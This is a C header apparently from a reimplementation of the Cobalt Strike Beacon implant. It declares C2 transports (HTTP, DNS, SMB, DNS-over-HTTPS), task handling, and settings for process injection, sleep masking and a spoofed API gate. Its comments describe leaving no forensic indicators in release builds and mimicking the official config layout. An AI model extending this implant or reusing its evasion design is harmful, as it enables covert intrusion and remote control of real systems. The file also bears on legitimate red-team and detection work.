#pragma once

/* ---- KDEBUG: on-target diagnostic tracing (build-time gated) ----
 * Release (default): every K-trace sink compiles to nothing - no file
 * writes, no IOCs. Debug variant (build.ps1 -ExtraProperties
 * BeaconKDebug=true) revives the four C:\\Users\\Public trace sinks for
 * bring-up battles. Call sites go through the KD / KDF / KDGEN3 macros
 * (spawn_trace.h defines KD as well): no-ops in release, so neither the
 * call nor its label string is compiled in. */
#if defined(KDEBUG)
extern "C" {
void spawn_log(const char * msg, long v);
void boftrace(const char * fmt, ...);
void gen3_trace(const char * msg);
}
#  ifndef KD
#    define KD(tag, v)  spawn_log((tag), (long)(v))
#  endif
#  define KDF(...)        boftrace(__VA_ARGS__)
#  define KDGEN3(msg)     gen3_trace(msg)
#else
#  ifndef KD
#    define KD(tag, v)  ((void)0)
#  endif
#  define KDF(...)        ((void)0)
#  define KDGEN3(msg)     ((void)0)
#endif
void beacon(void * lpReserved);
void process_payload(char * buffer, unsigned int length);
void command_shell_callback(char * buffer, int length, int type);
void post_crypt_replay_error(unsigned int diff);

/* task tracking (proto.cpp). output_task tells whose frame is being sent:
 * nobody's (0), a task's, or a job's (then with the job's id). Each
 * transport sends its frames through command_shell_send;
 * command_shell_callback (callback.cpp) tags them first. */
typedef struct {
	unsigned int task_no;
	unsigned int job_id;
	int          has_job;
} task_out;
int  output_task(task_out * out);
unsigned int task_current_no(void);
void task_job_claimed(void);
void task_job_context(unsigned int task_no, unsigned int job_id);
/* a lifecycle frame for a task; job_id < 0 when there is none */
void task_notify(unsigned int type, unsigned int task_no, int job_id, const char * data, int length);
void command_shell_send(char * buffer, int length, int type);
/* int, not BOOL: this header is included ahead of windows.h */
void command_shell_post(char * buffer, int length, int type, int sendNow);
void process_payload(char * buffer, unsigned int length);

/* prototype for our error function */
void post_error(int error, char * fmt, ...); /* error with formatted args, I guess */
void post_error_na(int error);			/* error with no args */
void post_error_d(int error, int arg);  /* error with a single arg */
void post_error_dd(int error, int arg1, int arg2); /* error with two # args */
void post_error_s(int error, char * text); /* error with a single string arg */
void post_error_sd(int error, char * arg1, int arg2); /* error with a string and a # arg */

#define BEACON_PROTO_HTTP         0x00
#define BEACON_PROTO_DNS          0x01
#define BEACON_PROTO_SMB          0x02
#define BEACON_PROTO_TCP_REVERSE  0x04
#define BEACON_PROTO_HTTPS        0x08
#define BEACON_PROTO_TCP_BIND     0x10

#define IS_HTTPS ( (setting_short(SETTING_PROTOCOL) & BEACON_PROTO_HTTPS) == BEACON_PROTO_HTTPS )

extern char myargs[];

typedef struct {
	int  myid;         /* agent id */
	int  length;       /* length of metadata */
	char data[1024];   /* session metadata */
} sessdata;

/* setting constants */
#define SETTING_PROTOCOL   1
#define SETTING_PORT       2
#define SETTING_SLEEPTIME  3
#define SETTING_MAXGET     4
#define SETTING_JITTER     5
#define SETTING_MAXDNS     6
#define SETTING_PUBKEY     7
#define SETTING_DOMAINS    8
#define SETTING_USERAGENT  9
#define SETTING_SUBMITURI  10
#define SETTING_C2_RECOVER 11
#define SETTING_C2_REQUEST 12
#define SETTING_C2_POSTREQ 13
#define DEPRECATED_SETTING_SPAWNTO 14
#define SETTING_PIPENAME   15
#define DEPRECATED_SETTING_KILLDATE_YEAR  16
/* ^ RE-PURPOSED in 4.9 as the BOF allocator (0=VirtualAlloc, 1=MapViewOfFile, 2=HeapAlloc) */
#define SETTING_BOF_ALLOCATOR   16
#define DEPRECATED_SETTING_KILLDATE_MONTH 17
/* ^ RE-PURPOSED in 4.9 as the syscall method selector (BeaconSyscallMethod) */
#define SETTING_SYSCALL_METHOD  17
#define DEPRECATED_SETTING_KILLDATE_DAY   18
#define SETTING_DNS_IDLE       19
#define SETTING_DNS_SLEEP      20
#define SETTING_C2_VERB_GET    26
#define SETTING_C2_VERB_POST   27
#define SETTING_C2_CHUNK_POST  28
#define SETTING_SPAWNTO_X86    29
#define SETTING_SPAWNTO_X64    30
#define SETTING_CRYPTO_SCHEME  31
#define SETTING_PROXY_CONFIG   32
#define SETTING_PROXY_USER     33
#define SETTING_PROXY_PASSWORD 34
#define SETTING_PROXY_BEHAVIOR 35
// #define DEPRECATED_SETTING_INJECT_OPTIONS 36  (...RE-PURPOSED in 4.5)
#define SETTING_WATERMARK_HASH 36
#define SETTING_WATERMARK      37
#define SETTING_CLEANUP        38
#define SETTING_CFG_CAUTION    39
#define SETTING_KILLDATE       40
#define SETTING_GARGLE_NOOK     41
#define SETTING_GARGLE_SECTIONS 42
#define SETTING_PROCINJ_PERMS_I     43
#define SETTING_PROCINJ_PERMS       44
#define SETTING_PROCINJ_MINALLOC    45
#define SETTING_PROCINJ_TRANSFORM_X86 46
#define SETTING_PROCINJ_TRANSFORM_X64 47
#define DEPRECATED_SETTING_PROCINJ_ALLOWED     48
/* ^ RE-PURPOSED in 4.9: 1 = BOFs reuse injected memory (bof_reuse_memory) */
#define SETTING_BOF_REUSE_MEMORY   48
#define SETTING_BINDHOST            49
#define SETTING_HTTP_NO_COOKIES     50
#define SETTING_PROCINJ_EXECUTE     51
#define SETTING_PROCINJ_ALLOCATOR   52
#define SETTING_PROCINJ_STUB        53 /* NOTE: this is a fake constant. It's the MD5 sum of cobaltstrike.jar. This constant is used
										* because it will show in the decompiled Java source code for Cobalt Strike */
#define SETTING_HOST_HEADER         54
#define SETTING_EXIT_FUNK           55
#define SETTING_SSH_BANNER          56
#define SETTING_SMB_FRAME_HEADER    57
#define SETTING_TCP_FRAME_HEADER    58
#define SETTING_HEADERS_REMOVE      59

#define SETTING_DNS_BEACON_BEACON             60
#define SETTING_DNS_BEACON_GET_A              61
#define SETTING_DNS_BEACON_GET_AAAA           62
#define SETTING_DNS_BEACON_GET_TXT            63
#define SETTING_DNS_BEACON_PUT_METADATA       64
#define SETTING_DNS_BEACON_PUT_OUTPUT         65

#define SETTING_DNSRESOLVER                   66
#define SETTING_DOMAIN_STRATEGY               67
#define SETTING_DOMAIN_STRATEGY_SECONDS       68
#define SETTING_DOMAIN_STRATEGY_FAIL_X        69
#define SETTING_DOMAIN_STRATEGY_FAIL_SECONDS  70

#define SETTING_MAX_RETRY_STRATEGY_ATTEMPTS   71
#define SETTING_MAX_RETRY_STRATEGY_INCREASE   72
#define SETTING_MAX_RETRY_STRATEGY_DURATION   73

/* Settings 74 and up carry the official numbers and types, so a config
 * ripper reads a payload of ours the way it reads an official one. 1-73 is
 * the stock table (every public parser has it). 74-91 is the table Fox-IT's
 * dissect.cobaltstrike read off real beacons - the only public source for
 * it; where another source exists it agrees (the official 4.9.1 client
 * writes 75 and 76, the sleepmask kit's WinApi enum is the order of 78).
 * Parsed generically by settings_init; consumed where noted.
 *
 *  74  masked watermark (4.7) - not baked here
 *  75  host profile, up to 1024B (4.9)
 *  76  data store size (4.9)
 *  77  http-beacon data_required (4.10): 1 = the team server puts data in
 *      every answer, so a 200 with no body is not the team server
 *  78  stage.beacon_gate (4.10): one byte per API the profile gates
 *  79  http-post client_max_post_get_packet (4.11)
 *  80  http-post client_max_post_post_size (4.11)
 *  81-87  dns-over-https (4.11): enabled, verb, user agent, proxy server,
 *      servers, accept types, headers
 *  88  process-inject drip loading (4.12), 89 its delay
 *  90  in no sample Fox-IT saw
 *  91  checkin_delay (4.13)
 * Not documented anywhere public, so ours: the code of the verb in 82 (the
 * manual says "GET or POST"; 1 is GET), and whether 88 is the option's
 * switch or a size - it is the switch here, the chunk size is
 * SETTING_PROCINJ_DRIP_SIZE.
 * 87 is not baked: the dns-over-https block's header statements are not
 * implemented. */
#define SETTING_HOST_PROFILES     75 /* 4.9 Host Profiles, up to 1024B — hostprof_reload/apply */
#define SETTING_DATA_STORE_SIZE   76 /* .stage.data_store_size */
#define SETTING_HTTP_DATA_REQUIRED    77 /* .http-beacon.data_required; read by the HTTP channels */
#define SETTING_BEACON_GATE           78 /* .stage.beacon_gate, 23 bytes - setting_gate_mask */
#define SETTING_C2_CHUNK_POST_PACKET_SIZE 79 /* .http-post.client_max_post_get_packet */
#define SETTING_C2_CHUNK_POST_POST_SIZE   80 /* .http-post.client_max_post_post_size */
#define C2_CHUNK_GET_MAX 4096                  /* the documented ceiling of client_max_post_get_size */
#define SETTING_DNS_DOH_ENABLED       81 /* dns-beacon.comm_mode "dns-over-https" */
#define SETTING_DNS_DOH_VERB          82 /* 1 = GET, anything else POST - the default, and what a missing setting reads as */
#define SETTING_DNS_DOH_USERAGENT     83
#define SETTING_DNS_DOH_PROXY_SERVER  84 /* dns-beacon.dns-over-https.doh_proxy_server */
#define SETTING_DNS_DOH_SERVERS       85 /* https://host[:port]/path */
#define SETTING_DNS_DOH_ACCEPT        86 /* application/dns-message */
#define SETTING_DNS_DOH_HEADERS       87 /* not baked here */
#define SETTING_PROCINJ_DRIP_LOAD     88 /* .process-inject.use_driploading, 0 or 1 */
#define SETTING_PROCINJ_DRIP_LOAD_DELAY 89 /* .process-inject.dripload_delay */
#define SETTING_CHECKIN_DELAY         91 /* .checkin_delay (4.13): the first check-in waits this long */

/* Ours. The official table goes on from 91, so our own settings live at
 * 0x100 and up: settings.cpp maps them to slots behind the official table.
 * The team server bakes the same numbers (BeaconPayload). */
#define SETTING_PRIVATE_BASE          0x100
#define SETTING_BOF_RESOURCE          (SETTING_PRIVATE_BASE + 0) /* .process-inject.bof_res blob → BeaconAddValue("bof_res") */
#define SETTING_PROCINJ_DRIP_SIZE     (SETTING_PRIVATE_BASE + 1) /* drip-loading chunk size for process injection; 0 = one write */
#define SETTING_RDLL_DRIP             (SETTING_PRIVATE_BASE + 2) /* twins of the DRIPC201 marker the TS patches into the stage */
#define SETTING_RDLL_DRIP_DELAY       (SETTING_PRIVATE_BASE + 3) /* (the marker is authoritative - readable before settings init) */
#define SETTING_UDC2_BOF              (SETTING_PRIVATE_BASE + 4) /* tier-2 item6 (4.12 UDC2): packed BOF (command-100 wire format), */
#define SETTING_UDC2_LENGTH           (SETTING_PRIVATE_BASE + 5) /* its binary-safe total length (1 = this beacon is UDC2; */
#define SETTING_UDC2_ENTRY            (SETTING_PRIVATE_BASE + 6) /* the BOF arrives with a data-store task), and the 'go' entry offset */
#define SETTING_BEACON_GATE_MODE      (SETTING_PRIVATE_BASE + 7) /* bit 1 = the spoofed executor (GATE_MODE_SPOOF) */

/* 4.10 http-beacon data_required: what a 200 with no body at all is, for the
 * HTTP channels (channel.cpp, channel_winhttp.cpp). With the option on the
 * team server puts data in every answer - "nothing to do" is an encrypted
 * empty task - so an empty body is not the team server: -1, and the host
 * counts as failed. With the option off it is the idle answer: 0. Nothing is
 * judged by the length of its body any more - the idle answer is decrypted
 * like any other. */
#define HTTP_EMPTY_BODY()   (setting_short(SETTING_HTTP_DATA_REQUIRED) != 0 ? -1 : 0)

/* our various funks */
#define EXIT_FUNK_PROCESS 0
#define EXIT_FUNK_THREAD  1

#define HOST_STRATEGY_ROUND_ROBIN 0
#define HOST_STRATEGY_RANDOM      1
#define HOST_STRATEGY_EVENT       2

/* settings related code - C linkage: channel_doh.c is a C translation
 * unit (dnsb x86/x64 link both worlds; CI 2026-11-05) */
#ifdef __cplusplus
extern "C" {
#endif
unsigned short setting_short(int field);
unsigned int   setting_int(int field);
char *         setting_ptr(int field);
unsigned int   setting_len(int field);      /* strlen semantics (ASCIIZ settings) */
void           setting_apply_int(int field, int value); /* live-table write (C-58 gate toggle) */
unsigned int   setting_length(int field);   /* malloc'd blob size (binary TLV settings) */
/* setting 78 (stage.beacon_gate) as the per-API bitmask gate_api_enabled
 * tests: bit i is set when byte i of the blob is non-zero */
unsigned int   setting_gate_mask(void);
#ifdef __cplusplus
}
#endif

/* maintenance */
void settings_init(void * bptr);
void * get_beacon_ptr();
/* the sleep-mask object patched into the SSSS region: decode it (flag:
 * 4.10+ entry contract), or just ask for the flag */
int sleepmask_decode(char * out, int max, int * contract410);
int sleepmask_contract(void);
/* the size the TS patches behind the marker (16384, 65536 on the x64 sleeve) */
#ifndef SLEEPMASK_REGION_PATCH
#define SLEEPMASK_REGION_PATCH 16384
#endif

/* yes, this is useful! */
unsigned int bigger_rand();

/* debugging! FTW */
// void dlog(char * fmt, ...);

/* C-56 (4.11 http shaping): 79 and 80 are 0 = legacy behavior (2MB post
 * buffer / 4096 download bytes per check-in cycle), non-zero = the caps the
 * profile asks for. */

/* 4.12 UDC2 (beacon_udc2.cpp) - beacon.h is included before windows.h
 * in some translation units, so spell the return types out */
#ifdef __cplusplus
extern "C" {
#endif
int  udc2_enabled(void);
int  udc2_init(void);
int  udc2_cycle(char * recv, int max);
void udc2_close(void);
void udc2_queue(char * data, int length);
#ifdef __cplusplus
}
#endif
